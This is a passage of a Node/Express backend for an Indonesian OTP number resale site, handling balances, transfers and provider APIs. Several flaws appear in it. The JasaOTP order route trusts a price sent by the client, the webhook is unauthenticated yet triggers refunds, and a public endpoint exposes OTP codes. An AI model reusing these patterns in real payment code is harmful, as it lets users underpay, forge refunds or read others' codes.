        if (otp_markup_percent !== undefined) settings.otp_markup_percent = Number(otp_markup_percent);
        if (deposit_admin_fee !== undefined) settings.deposit_admin_fee = Number(deposit_admin_fee);
        
        await settings.save();
        res.json({ success: true, message: 'Pengaturan Fee & Markup berhasil disimpan!', data: settings });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// 3. [PUBLIC] Endpoint untuk Frontend (Order OTP) agar tahu persentase markup
app.get('/api/public/fee-settings', async (req, res) => {
    try {
        await connectDB();
        const settings = await getAppSettings();
        res.json({ success: true, otp_markup_percent: settings.otp_markup_percent });
    } catch (err) {
        res.json({ success: true, otp_markup_percent: 10 }); // Fallback 10%
    }
});

// ==========================================
// API BARU: ADMIN UPDATE STATUS & LOGIKA SALDO PINTAR
// ==========================================
app.post('/api/admin/transactions/update', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { trxId, newStatus } = req.body;

        const trx = await Transaction.findOne({ trxId });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        // Jika status tidak berubah, abaikan
        if (trx.status === newStatus) return res.json({ success: true });

        const user = await User.findById(trx.userId);
        if (!user) return res.status(404).json({ success: false, message: 'User tidak ditemukan' });

        // ----------------------------------------------------
        // 1. LOGIKA UNTUK DEPOSIT (Menambah Saldo di Akhir)
        // ----------------------------------------------------
        if (trx.type === 'deposit') {
            if ((newStatus === 'success' || newStatus === 'completed') && (trx.status === 'pending' || trx.status === 'waiting')) {
                // Pending -> Success: Tambah saldo sesuai nominal asli (amount), BUKAN total tagihan (total)
                user.balance += trx.amount;
            } 
            else if ((newStatus === 'cancel' || newStatus === 'canceled') && (trx.status === 'success' || trx.status === 'completed')) {
                // Success -> Cancel (Admin salah klik success, lalu dianulir): Tarik lagi saldonya
                user.balance -= trx.amount;
            }
            // Jika Pending -> Cancel: Tidak ada aksi ke saldo, karena uang memang belum masuk.
        } 
        
        // ----------------------------------------------------
        // 2. LOGIKA UNTUK ORDER OTP (Potong Saldo di Awal)
        // ----------------------------------------------------
        else if (trx.type === 'order_otp') {
            if ((newStatus === 'cancel' || newStatus === 'canceled') && (trx.status === 'waiting' || trx.status === 'completed')) {
                // Waiting/Completed -> Cancel: Kembalikan uang user (REFUND)
                user.balance += trx.amount;
            } 
            else if ((newStatus === 'success' || newStatus === 'completed') && (trx.status === 'cancel' || trx.status === 'canceled')) {
                // Cancel -> Completed (Admin salah klik cancel, lalu diubah ke success): Potong lagi saldonya
                user.balance -= trx.amount;
            }
            // Jika Waiting -> Completed: Tidak ada aksi ke saldo, karena uang sudah dipotong saat user order.
        }

        // Simpan perubahan Saldo User
        await user.save();
        
        // Simpan perubahan Status Transaksi
        trx.status = newStatus;
        await trx.save();

        res.json({ success: true, message: `Status berhasil diubah menjadi ${newStatus.toUpperCase()}!` });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// API BARU: AMBIL SELURUH TRANSAKSI (UNTUK SCROLL & SEARCH ADMIN)
// ==========================================
app.get('/api/admin/transactions/all', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        // Ambil semua transaksi, urutkan dari yang terbaru, dan populate nama usernya
        const transactions = await Transaction.find()
            .sort({ createdAt: -1 })
            .populate('userId', 'username');
            
        // Hitung total Omset (Semua transaksi sukses)
        const successTrx = transactions.filter(t => t.status === 'success' || t.status === 'completed');
        const totalOmset = successTrx.reduce((sum, t) => sum + (t.amount || 0), 0);

        res.json({ success: true, data: transactions, totalOmset });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});


// ==========================================
// ENDPOINT: TRANSFER SALDO (P2P / ANTAR PENGGUNA)
// ==========================================
app.post('/api/transfer', protect, async (req, res) => {
    const { targetUsername, amount, password, note } = req.body;
    const transferAmount = parseInt(amount);

    if (!targetUsername || !transferAmount || !password) {
        return res.status(400).json({ success: false, message: 'Semua kolom wajib diisi!' });
    }
    if (transferAmount < 1) {
        return res.status(400).json({ success: false, message: 'Minimal transfer Rp 1' });
    }

    try {
        await connectDB();
        const sender = await User.findById(req.user._id);

        // 1. Cek apakah transfer ke diri sendiri
        if (sender.username.toLowerCase() === targetUsername.toLowerCase()) {
            return res.status(400).json({ success: false, message: 'Tidak bisa transfer ke akun sendiri!' });
        }

        // 2. Cek Password Pengirim (Keamanan Ganda)
        const isMatch = await bcrypt.compare(password, sender.password);
        if (!isMatch) {
            return res.status(401).json({ success: false, message: 'Password salah! Transaksi dibatalkan.' });
        }

        // 3. Cek Saldo Pengirim
        if (sender.balance < transferAmount) {
            return res.status(400).json({ success: false, message: 'Saldo Anda tidak mencukupi.' });
        }

        // 4. Cari Penerima
        const receiver = await User.findOne({ 
            $or: [{ username: targetUsername }, { email: targetUsername }] 
        });
        
        if (!receiver) {
            return res.status(404).json({ success: false, message: 'Username penerima tidak ditemukan.' });
        }

        // 5. EKSEKUSI TRANSFER (Potong & Tambah Saldo)
        sender.balance -= transferAmount;
        receiver.balance += transferAmount;

        await sender.save();
        await receiver.save();

        // 6. Buat ID Transaksi & Catat Riwayat
        const trxIdOut = `TRF-OUT-${Math.floor(Math.random() * 9999999)}`;
        const trxIdIn = `TRF-IN-${Math.floor(Math.random() * 9999999)}`;

        // Riwayat untuk Pengirim
        await Transaction.create({
            userId: sender._id, trxId: trxIdOut, type: 'transfer_out', 
            serviceName: `Transfer ke ${receiver.username}`,
            amount: transferAmount, total: transferAmount, status: 'success',
            otp_code: note || '-' // Meminjam kolom otp_code untuk menyimpan catatan/pesan
        });

        // Riwayat untuk Penerima
        await Transaction.create({
            userId: receiver._id, trxId: trxIdIn, type: 'transfer_in', 
            serviceName: `Terima dari ${sender.username}`,
            amount: transferAmount, total: transferAmount, status: 'success',
            otp_code: note || '-'
        });

        res.json({ 
            success: true, 
            message: 'Transfer berhasil!', 
            data: { 
                trxId: trxIdOut, 
                receiver: receiver.username, 
                amount: transferAmount, 
                note: note || '-',
                time: new Date().toISOString()
            } 
        });

    } catch (err) {
        res.status(500).json({ success: false, message: 'Terjadi kesalahan sistem server.' });
    }
});

// ==========================================
// ROUTE API KHUSUS PROVIDER: JASA OTP (FIXED - PERBAIKAN)
// ==========================================

const JASAOTP_BASE_URL = 'https://api.jasaotp.id/v1';

// BACKEND: /api/jasaotp/countries
app.get('/api/jasaotp/countries', protect, async (req, res) => {
    try {
        // ✅ PASTIKAN: tidak pakai api_key (sesuai dokumentasi)
        const response = await axios.get('https://api.jasaotp.id/v1/negara.php', {
            timeout: 10000,
            headers: {
                'User-Agent': 'WarungNokos/1.0'
            }
        });
        
        console.log('Response dari Jasa OTP:', JSON.stringify(response.data, null, 2));
        
        // ✅ Format response yang dikembalikan ke frontend
        // Frontend mengharapkan: { data: [...] }
        let countries = [];
        
        if (response.data.data && Array.isArray(response.data.data)) {
            countries = response.data.data;
        } else if (Array.isArray(response.data)) {
            countries = response.data;
        } else {
            // Fallback: coba ambil dari object
            countries = Object.values(response.data).filter(item => item.id_negara || item.id);
        }
        
        res.json({ 
            success: true, 
            data: countries 
        });
        
    } catch (err) {
        console.error('Error fetch countries:', err.message);
        res.status(500).json({ 
            success: false, 
            message: "Gagal memuat negara dari Jasa OTP",
            error: err.message 
        });
    }
});

// 2. Daftar Layanan
app.get('/api/jasaotp/services/:countryId', protect, async (req, res) => {
    try {
        const { countryId } = req.params;
        const response = await axios.get(`${JASAOTP_BASE_URL}/layanan.php?negara=${countryId}`);
        
        const rawData = response.data[countryId];
        if (!rawData) return res.json({ success: true, data: [] });

        const appSet = await getAppSettings();
        const persen = appSet.otp_markup_percent || 0;

        const formatted = Object.keys(rawData).map(key => {
            const item = rawData[key];
            const modal = parseInt(item.harga);
            const jual = Math.ceil(modal + (modal * (persen / 100)));
            return { layanan_code: key, layanan_name: item.layanan, harga_jual: jual, stok: item.stok };
        });

        res.json({ success: true, data: formatted });
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal memuat layanan." });
    }
});

// 3. Daftar Operator
app.get('/api/jasaotp/operators/:countryId', protect, async (req, res) => {
    try {
        const { countryId } = req.params;
        const response = await axios.get(`${JASAOTP_BASE_URL}/operator.php?negara=${countryId}`);
        
        const operators = response.data.data ? response.data.data[countryId] : [];
        res.json({ success: true, data: operators });
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal memuat operator." });
    }
});

// 4. Beli Nomor
app.post('/api/jasaotp/order', protect, async (req, res) => {
    const { negara, layanan, operator, service_name, price_jual } = req.body;
    const JASAOTP_KEY = process.env.JASAOTP_API_KEY;
    
    try {
        const user = await User.findById(req.user._id);
        const finalPrice = parseInt(price_jual);

        if (user.balance < finalPrice) {
            return res.status(400).json({ success: false, message: "Saldo tidak cukup." });
        }

        const url = `${JASAOTP_BASE_URL}/order.php?api_key=${JASAOTP_KEY}&negara=${negara}&layanan=${layanan}&operator=${operator || 'any'}`;
        const response = await axios.get(url);
        const d = response.data;

        if (!d.success) {
            return res.status(400).json({ success: false, message: d.message });
        }

        user.balance -= finalPrice;
        await user.save();

        const customTrxId = await getNextTrxId();
        const appSet = await getAppSettings();
        let profit = 0;
        if (appSet.otp_markup_percent > 0) {
            profit = Math.ceil(finalPrice - (finalPrice / (1 + (appSet.otp_markup_percent / 100))));
        }

        // ✅ PERBAIKAN: Ganti rumahOtpId menjadi jasaOtpOrderId
        const newOrder = await Transaction.create({
            userId: user._id, 
            trxId: customTrxId, 
            jasaOtpOrderId: d.data.order_id,  // ✅ Berubah dari rumahOtpId
            provider: 'jasaotp',               // ✅ Tambahkan provider name
            type: 'order_otp_jasaotp', 
            serviceName: service_name, 
            phoneNumber: d.data.number,
            amount: finalPrice, 
            total: finalPrice, 
            fee: profit, 
            status: 'waiting'
        });

        res.json({ success: true, data: { trxId: newOrder.trxId, phoneNumber: newOrder.phoneNumber } });
    } catch (err) { 
        console.error(err);
        res.status(400).json({ success: false, message: "Server provider sibuk." }); 
    }
});

// 5. Cek SMS
app.get('/api/jasaotp/status/:orderId', protect, async (req, res) => {
    const JASAOTP_KEY = process.env.JASAOTP_API_KEY;
    try {
        const trx = await Transaction.findOne({ trxId: req.params.orderId, userId: req.user._id });
        if (!trx) return res.status(404).json({ success: false });

        if (trx.status === 'completed' || trx.status === 'canceled') {
            return res.json({ success: true, status: trx.status, otp_code: trx.otp_code });
        }

        // ✅ PERBAIKAN: Gunakan jasaOtpOrderId (bukan rumahOtpId)
        const response = await axios.get(`${JASAOTP_BASE_URL}/sms.php?api_key=${JASAOTP_KEY}&id=${trx.jasaOtpOrderId}`);
        const d = response.data;

        if (d.success && d.data && d.data.otp) {
            await Transaction.updateOne({ _id: trx._id }, { 
                $set: { status: 'completed', otp_code: d.data.otp } 
            });
            
            const user = await User.findById(trx.userId);
            sendTelegramNotifJasaOtp('otp', { 
                trxId: trx.trxId, 
                username: user.username, 
                serviceName: trx.serviceName, 
                phoneNumber: trx.phoneNumber, 
                otpCode: d.data.otp, 
                price: trx.amount
            });
            
            return res.json({ success: true, status: 'completed', otp_code: d.data.otp });
        } 
        
        // Cek apakah order sudah kadaluarsa/dibatalkan oleh sistem
        if (d.message && (d.message.toLowerCase().includes('cancel') || d.message.toLowerCase().includes('refund'))) {
            await Transaction.updateOne({ _id: trx._id }, { $set: { status: 'canceled' } });
            
            const user = await User.findById(trx.userId);
            user.balance += trx.amount;
            await user.save();
            
            return res.json({ success: true, status: 'canceled' });
        }
        
        res.json({ success: true, status: 'waiting' });
    } catch (err) { 
        console.error(err);
        res.status(500).json({ success: false }); 
    }
});

// 6. Batalkan Pesanan
app.post('/api/jasaotp/cancel', protect, async (req, res) => {
    const JASAOTP_KEY = process.env.JASAOTP_API_KEY;
    try {
        const trx = await Transaction.findOne({ trxId: req.body.trxId, userId: req.user._id });
        
        if (!trx || trx.status !== 'waiting') {
            return res.status(400).json({ success: false, message: "Pesanan tidak dapat dibatalkan." });
        }

        // ✅ PERBAIKAN: Gunakan jasaOtpOrderId (bukan rumahOtpId)
        const response = await axios.get(`${JASAOTP_BASE_URL}/cancel.php?api_key=${JASAOTP_KEY}&id=${trx.jasaOtpOrderId}`);
        
        if (response.data.success) {
            await Transaction.updateOne({ _id: trx._id }, { $set: { status: 'canceled' } });
            
            const user = await User.findById(req.user._id);
            user.balance += trx.amount;
            await user.save();
            
            return res.json({ success: true, message: "Pesanan dibatalkan, saldo dikembalikan." });
        }
        
        res.status(400).json({ success: false, message: response.data.message });
    } catch (err) { 
        console.error(err);
        res.status(400).json({ success: false, message: "Gagal membatalkan pesanan." }); 
    }
});

// ==============================================================================
// 🚀 ALL ENDPOINTS: PROVIDER SMSCODE (KHUSUS HALAMAN JASA OTP SMSCODE)
// ==============================================================================

// Pastikan Anda sudah menambahkan API Token di Vercel Environment Variables (.env)
// SMSCODE_API_TOKEN=token_anda_di_sini

const getSmscodeHeader = () => {
    return {
        'Authorization': `Bearer ${process.env.SMSCODE_API_TOKEN}`,
        'Content-Type': 'application/json'
    };
};

// ---------------------------------------------------------
// 1. Ambil Daftar Negara (SMSCode)
// ---------------------------------------------------------
app.get('/api/smscode/countries', protect, async (req, res) => {
    try {
        const response = await axios.get('https://api.smscode.gg/v1/catalog/countries', { headers: getSmscodeHeader() });
        res.json(response.data);
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal mengambil data negara SMSCode." });
    }
});

// ---------------------------------------------------------
// 2. Ambil Daftar Layanan/Aplikasi (SMSCode)
// ---------------------------------------------------------
app.get('/api/smscode/services', protect, async (req, res) => {
    try {
        const { country_id } = req.query;
        let url = 'https://api.smscode.gg/v1/catalog/services';
        if (country_id) url += `?country_id=${country_id}`;

        const response = await axios.get(url, { headers: getSmscodeHeader() });
        res.json(response.data);
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal mengambil data layanan SMSCode." });
    }
});

// ---------------------------------------------------------
// 3. Ambil Daftar Produk & Harga (DENGAN MARKUP DINAMIS)
// ---------------------------------------------------------
app.get('/api/smscode/products', protect, async (req, res) => {
    try {
        const { country_id, platform_id } = req.query;
        let url = `https://api.smscode.gg/v1/catalog/products?limit=1000`;
        if (country_id) url += `&country_id=${country_id}`;
        if (platform_id) url += `&platform_id=${platform_id}`;

        const response = await axios.get(url, { headers: getSmscodeHeader() });

        if (response.data.success && response.data.data) {
            const appSet = await getAppSettings();
            const persen = appSet.otp_markup_percent || 0;

            // Markup harga dari modal SMSCode
            response.data.data = response.data.data.map(product => {
                if (product.price) {
                    const modal = parseFloat(product.price);
                    const finalPrice = Math.ceil(modal + (modal * (persen / 100)));
                    return {
                        ...product,
                        price: finalPrice, 
                        modal_price: modal, // Opsional: kirim ke frontend jika butuh validasi ulang
                        price_format: `Rp${finalPrice.toLocaleString('id-ID')}`
                    };
                }
                return product;
            });
        }
        res.json(response.data);
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal mengambil produk SMSCode." });
    }
});

// 3. ORDER OTP (SMSCODE) - FIX LOGIKA PENGECEKAN HARGA
app.post('/api/smscode/order', protect, async (req, res) => {
    // 🔥 PERBAIKAN: Tangkap data nama negara, emoji, dan logo aplikasi dari Frontend
    const { product_id, app_id, country_id, service_name, country_name, country_emoji, app_logo } = req.body; 
    
    try {
        const user = await User.findById(req.user._id);

        const checkUrl = `https://api.smscode.gg/v1/catalog/products?platform_id=${app_id}&country_id=${country_id}`;
        const prodRes = await axios.get(checkUrl, { headers: getSmscodeHeader() });
        
        const targetProduct = prodRes.data?.data?.find(p => p.id == product_id);

        if (!targetProduct) {
            return res.status(404).json({ success: false, message: 'Produk tidak ditemukan di katalog provider' });
        }

        const modalProvider = targetProduct.price;
        const appSet = await getAppSettings();
        const persen = appSet.otp_markup_percent || 0;
        const finalPrice = Math.ceil(modalProvider + (modalProvider * (persen / 100)));
        const keuntunganAdmin = finalPrice - modalProvider;

        if (user.balance < finalPrice) {
            return res.status(400).json({ success: false, message: `Saldo tidak cukup. Harga: Rp ${finalPrice.toLocaleString('id-ID')}` });
        }
        
        user.balance -= finalPrice;
        await user.save();

        const idempotencyKey = `wn-order-${user._id}-${Date.now()}`;
        try {
            const orderRes = await axios.post('https://api.smscode.gg/v1/orders/create', {
                product_id: parseInt(product_id),
                quantity: 1
            }, {
                headers: { ...getSmscodeHeader(), 'Idempotency-Key': idempotencyKey }
            });

            const d = orderRes.data;
            if (!d.success || !d.data.orders.length) throw new Error("Gagal order");

            const orderData = d.data.orders[0];
            const customTrxId = await getNextTrxId();

            // 🔥 PERBAIKAN: Masukkan data negara & logo ke Database
            const newOrder = await Transaction.create({
                userId: user._id, 
                trxId: customTrxId, 
                rumahOtpId: orderData.id.toString(), 
                provider: 'smscode', 
                type: 'order_otp',
                serviceName: service_name || targetProduct.name, 
                phoneNumber: orderData.phone_number, 
                amount: finalPrice, 
                total: finalPrice,
                fee: keuntunganAdmin > 0 ? keuntunganAdmin : 0, 
                status: 'waiting',
                appLogo: app_logo || ''                     // <--- SIMPAN KE DB
            });

            res.json({ 
                success: true, 
                data: {
                    trxId: newOrder.trxId, serviceName: newOrder.serviceName,
                    phoneNumber: newOrder.phoneNumber, amount: newOrder.amount,
                    status: newOrder.status, createdAt: newOrder.createdAt
                } 
            });

        } catch (apiErr) {
            user.balance += finalPrice; 
            await user.save();
            const errorMsg = apiErr.response?.data?.error?.message || 'Gagal order nomor dari provider pusat';
            return res.status(400).json({ success: false, message: errorMsg });
        }
    } catch (err) { 
        res.status(500).json({ success: false, message: 'Gangguan server backend' }); 
    }
});



// =========================================================
// 4. CEK STATUS OTP (SMSCODE) - [UPDATE BUG FIX & NOTIF V2]
// =========================================================
app.get('/api/smscode/status/:orderId', protect, async (req, res) => {
    try {
        const trx = await Transaction.findOne({ trxId: req.params.orderId, userId: req.user._id, provider: 'smscode' });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan di database lokal' });

        if (trx.status === 'completed' || trx.status === 'canceled') {
            return res.json({ success: true, status: trx.status, otp_code: trx.otp_code });
        }

        try {
            const response = await axios.get(`https://api.smscode.gg/v1/orders/${trx.rumahOtpId}`, { headers: getSmscodeHeader() });
            const d = response.data.data;
            const currentStatus = d.status;

            if (currentStatus === 'OTP_RECEIVED' || currentStatus === 'COMPLETED') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                    { $set: { status: 'completed', otp_code: d.otp_code } },
                    { new: true }
                );

                if (updatedTrx) {
                    if (updatedTrx.fee > 0) { await distributeFeeToSubAdmin(updatedTrx.fee); }
                    const user = await User.findById(trx.userId);
                    
                    // 🔥 MENGGUNAKAN NOTIFIKASI V2 & MENGAMBIL otp_message DARI API SMSCODE
                    sendTelegramNotifSmsCode('otp', {
                        trxId: trx.trxId, 
                        username: user.username, 
                        serviceName: trx.serviceName,
                        phoneNumber: trx.phoneNumber, 
                        otpCode: d.otp_code, 
                        price: trx.amount, 
                        fullSms: d.otp_message // <-- Sesuai docs SMSCode
                    });
                    
                    return res.json({ success: true, status: 'completed', otp_code: d.otp_code });
                }
            } 
            else if (currentStatus === 'CANCELED' || currentStatus === 'EXPIRED') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                    { $set: { status: 'canceled' } },
                    { new: true }
                );
                // Kembalikan saldo
                if (updatedTrx) { await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } }); }
                return res.json({ success: true, status: 'canceled' });
            }

            return res.json({ success: true, status: currentStatus === 'ACTIVE' ? 'waiting' : 'pending', otp_code: d.otp_code });
            
        } catch (providerErr) {
            // TANGKAP ERROR PROVIDER AGAR TIDAK CRASH 500
            const msg = providerErr.response?.data?.error?.message || 'Gagal terhubung ke provider';
            return res.status(400).json({ success: false, message: msg });
        }

    } catch (err) { 
        res.status(500).json({ success: false, message: 'Terjadi kesalahan sistem internal' }); 
    }
});


// =========================================================
// 5. CANCEL OTP (SMSCODE) - [UPDATE BUG FIX]
// =========================================================
app.post('/api/smscode/cancel', protect, async (req, res) => {
    try {
        const trx = await Transaction.findOne({ trxId: req.body.trxId, userId: req.user._id, provider: 'smscode' });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        if (trx.status === 'canceled' || trx.status === 'completed') {
            return res.status(400).json({ success: false, message: 'Transaksi sudah selesai atau batal' });
        }

        try {
            const response = await axios.post('https://api.smscode.gg/v1/orders/cancel', { id: Number(trx.rumahOtpId) }, { headers: getSmscodeHeader() });
            
            if (response.data.success) {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['canceled', 'completed'] } }, 
                    { $set: { status: 'canceled' } }, 
                    { new: true } 
                );
                if (updatedTrx) {
                    const user = await User.findById(req.user._id);
                    user.balance += trx.amount; 
                    await user.save();
                }
                return res.json({ success: true, message: 'Berhasil dibatalkan' });
            }
        } catch (providerErr) {
            const errMsg = providerErr.response?.data?.error?.message || '';
            const errCode = providerErr.response?.data?.error?.code || '';

            // 🔥 LOGIKA CERDAS: Jika provider bilang order SUDAH BATAL, maka kita sinkronkan database dan REFUND otomatis!
            if (errMsg.toLowerCase().includes('canceled') || errCode === 'NOT_FOUND') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['canceled', 'completed'] } }, 
                    { $set: { status: 'canceled' } }, 
                    { new: true } 
                );
                if (updatedTrx) {
                    const user = await User.findById(req.user._id);
                    user.balance += trx.amount; 
                    await user.save();
                }
                return res.json({ success: true, message: 'Disinkronkan: Order telah batal di pusat.' });
            }

            if (errCode === 'CANCEL_TOO_EARLY') {
                return res.status(400).json({ success: false, message: 'Tunggu 2 menit sebelum membatalkan.' });
            }

            return res.status(400).json({ success: false, message: errMsg || 'Gagal membatalkan di provider' });
        }
    } catch (err) {
        res.status(500).json({ success: false, message: 'Terjadi kesalahan sistem internal' });
    }
});


// =========================================================
// 6. WEBHOOK LISTENER (REALTIME OTP MASUK)
// =========================================================
app.post('/api/webhook/smscode', async (req, res) => {
    try {
        const { event, data } = req.body;
        if (!event || !data) return res.sendStatus(400);

        const trx = await Transaction.findOne({ rumahOtpId: String(data.order_id), provider: 'smscode' });
        if (!trx) return res.sendStatus(200);

        if (event === 'order.otp_received' || event === 'order.completed') {
            if (trx.status !== 'completed') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                    { $set: { status: 'completed', otp_code: data.otp_code } },
                    { new: true }
                );

                if (updatedTrx) {
                    if (updatedTrx.fee > 0) { await distributeFeeToSubAdmin(updatedTrx.fee); }
                    const user = await User.findById(trx.userId);
                    
                    // 🔥 MENGGUNAKAN NOTIFIKASI V2 DI WEBHOOK
                    sendTelegramNotifSmsCode('otp', {
                        trxId: trx.trxId, 
                        username: user.username, 
                        serviceName: trx.serviceName,
                        phoneNumber: trx.phoneNumber, 
                        otpCode: data.otp_code, 
                        price: trx.amount, 
                        fullSms: data.otp_message // <-- Mengambil langsung dari payload Webhook
                    });
                }
            }
        } 
        else if (event === 'order.expired' || event === 'order.canceled') {
            const updatedTrx = await Transaction.findOneAndUpdate(
                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                { $set: { status: 'canceled' } },
                { new: true }
            );
            if (updatedTrx) { await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } }); }
        }

        res.sendStatus(200);
    } catch (error) { res.sendStatus(500); }
});

// ==========================================
// ENDPOINT: PENGATURAN UI WEB (LOGO & FAVICON)
// ==========================================
// 1. Ambil data pengaturan UI
app.get('/api/admin/ui-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const settings = await getAppSettings();
        res.json({ 
            success: true, 
            data: { 
                main_logo: settings.main_logo, 
                favicon: settings.favicon 
            } 
        });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// 2. Simpan pengaturan UI
app.post('/api/admin/ui-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { main_logo, favicon } = req.body;
        const settings = await getAppSettings();
        
        if (main_logo) settings.main_logo = main_logo;
        if (favicon) settings.favicon = favicon;
        
        await settings.save();
        res.json({ success: true, message: 'Pengaturan tampilan berhasil disimpan!' });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// ENDPOINT: DETAIL SINGLE TRANSAKSI & REDIRECT PAGE
// ==========================================

// 1. API Endpoint: Mengambil data JSON 1 spesifik transaksi
app.get('/api/transactions/detail/:trxId', protect, async (req, res) => {
    try {
        await connectDB();
        const trx = await Transaction.findOne({ trxId: req.params.trxId, userId: req.user._id });
        
        if (!trx) {
            return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan atau bukan milik Anda.' });
        }
        res.json({ success: true, data: trx });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memuat detail transaksi server.' });
    }
});

// ==========================================================
// 🆕 ENDPOINT: DAFTAR ORDER OTP AKTIF (SERVER-SIDE PERSISTENT LIST)
// Menggantikan localStorage 'active_otp_multi' di orderotp2.html
// Order dianggap "aktif" selama statusnya waiting/pending DAN
// belum ditandai 'done' oleh user (hideFromList = true)
// ==========================================================

// Tambahkan field hideFromList ke schema Transaction (letakkan dekat schema asli, atau gunakan updateOne langsung karena Mongoose fleksibel terhadap field baru walau tidak dideklarasikan eksplisit — namun agar aman & terquery, deklarasikan di schema):
// -> Cukup tambahkan baris ini di dalam transactionSchema yang sudah ada:
//    hideFromList: { type: Boolean, default: false }
// (Lihat instruksi penempatan di bagian bawah jawaban ini)

// 1. Ambil semua order OTP aktif milik user (server 2 / smscode) yang belum di-"Done"-kan
app.get('/api/smscode/active-orders', protect, async (req, res) => {
    try {
        await connectDB();

        // Auto-sweep dulu biar status yang sudah lewat waktu otomatis ke-refresh
        autoSweepPending(req.user._id).catch(() => {});

        const orders = await Transaction.find({
            userId: req.user._id,
            provider: 'smscode',
            type: 'order_otp',
            hideFromList: { $ne: true }
        }).sort({ createdAt: -1 });

        const data = orders.map(trx => ({
            trxId: trx.trxId,
            serviceName: trx.serviceName,
            phoneNumber: trx.phoneNumber,
            amount: trx.amount,
            status: trx.status, // waiting | completed | canceled
            otp_code: trx.otp_code,
            appLogo: trx.appLogo || '',
            createdAt: trx.createdAt
        }));

        res.json({ success: true, data });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memuat daftar order aktif' });
    }
});

// 2. Tandai 1 order sebagai "selesai dilihat" (Done) -> hilang dari list riwayat aktif
//    Hanya boleh dilakukan jika status sudah completed atau canceled (bukan waiting)
app.post('/api/smscode/mark-done', protect, async (req, res) => {
    try {
        await connectDB();
        const { trxId } = req.body;
        if (!trxId) return res.status(400).json({ success: false, message: 'trxId wajib diisi' });

        const trx = await Transaction.findOne({ trxId, userId: req.user._id, provider: 'smscode' });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        if (trx.status === 'waiting') {
            return res.status(400).json({ success: false, message: 'Order masih aktif, tidak bisa disembunyikan.' });
        }

        trx.hideFromList = true;
        await trx.save();

        res.json({ success: true, message: 'Order disembunyikan dari daftar aktif.' });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memproses permintaan.' });
    }
});

// ==========================================
// ENDPOINT: MANAJEMEN SESI (DEVICES)
// ==========================================

// Ambil daftar perangkat yang sedang login
app.get('/api/user/sessions', protect, async (req, res) => {
    try {
        const token = req.headers.authorization.split(' ')[1];
        const decoded = jwt.verify(token, process.env.JWT_SECRET);

        const sessions = await Session.find({ userId: req.user._id }).sort({ lastActive: -1 });

        const data = sessions.map(s => ({
            id: s.sessionId,
            deviceName: s.deviceName,
            userAgent: s.userAgent,
            ip: s.ipAddress,
            lastActive: s.lastActive,
            isCurrent: s.sessionId === decoded.sessionId
        }));

        res.json({ success: true, data });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memuat riwayat perangkat.' });
    }
});

// Hapus (Revoke) sesi perangkat tertentu atau semua perangkat lain
app.post('/api/user/sessions/revoke', protect, async (req, res) => {
    try {
        const { sessionId, revokeAllOthers } = req.body;
        const token = req.headers.authorization.split(' ')[1];
        const decoded = jwt.verify(token, process.env.JWT_SECRET);

        // Jika user memilih "Keluarkan Semua Perangkat Lain"
        if (revokeAllOthers) {
            await Session.deleteMany({ 
                userId: req.user._id, 
                sessionId: { $ne: decoded.sessionId } 
            });
            return res.json({ success: true, message: 'Semua perangkat lain telah dikeluarkan.' });
        }

        // Jika user menghapus 1 perangkat spesifik
        if (sessionId) {
            if (sessionId === decoded.sessionId) {
                return res.status(400).json({ success: false, message: 'Tidak bisa menghapus sesi yang sedang digunakan.' });
            }
            await Session.findOneAndDelete({ userId: req.user._id, sessionId });
            return res.json({ success: true, message: 'Akses perangkat berhasil dicabut.' });
        }

        res.status(400).json({ success: false, message: 'Parameter tidak lengkap.' });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mencabut akses perangkat.' });
    }
});

// ==========================================
// ENDPOINT PUBLIC: RIWAYAT OTP SUKSES (LIVE DATA UNTUK INDEX.HTML)
// ==========================================
app.get('/api/public/successful-otps', async (req, res) => {
    try {
        // Hapus fungsi protect agar bisa diakses tanpa login
        await connectDB();
        
        // Ambil data transaksi OTP yang sukses
        const otps = await Transaction.find({
            status: { $in: ['success', 'completed'] }, 
            type: { $in: ['order_otp', 'order_otp_jasaotp'] } 
        })
        .select('phoneNumber otp_code serviceName createdAt -_id') 
        .sort({ createdAt: -1 }) // 🔥 UBAH KE -1 (TERBARU) AGAR LIVE!
        .limit(20); // Ambil 20 data terbaru saja agar web sangat ringan

        // Sensor nomor HP demi privasi keamanan publik
        const safeData = otps.map(trx => {
            let maskedPhone = trx.phoneNumber || "-";
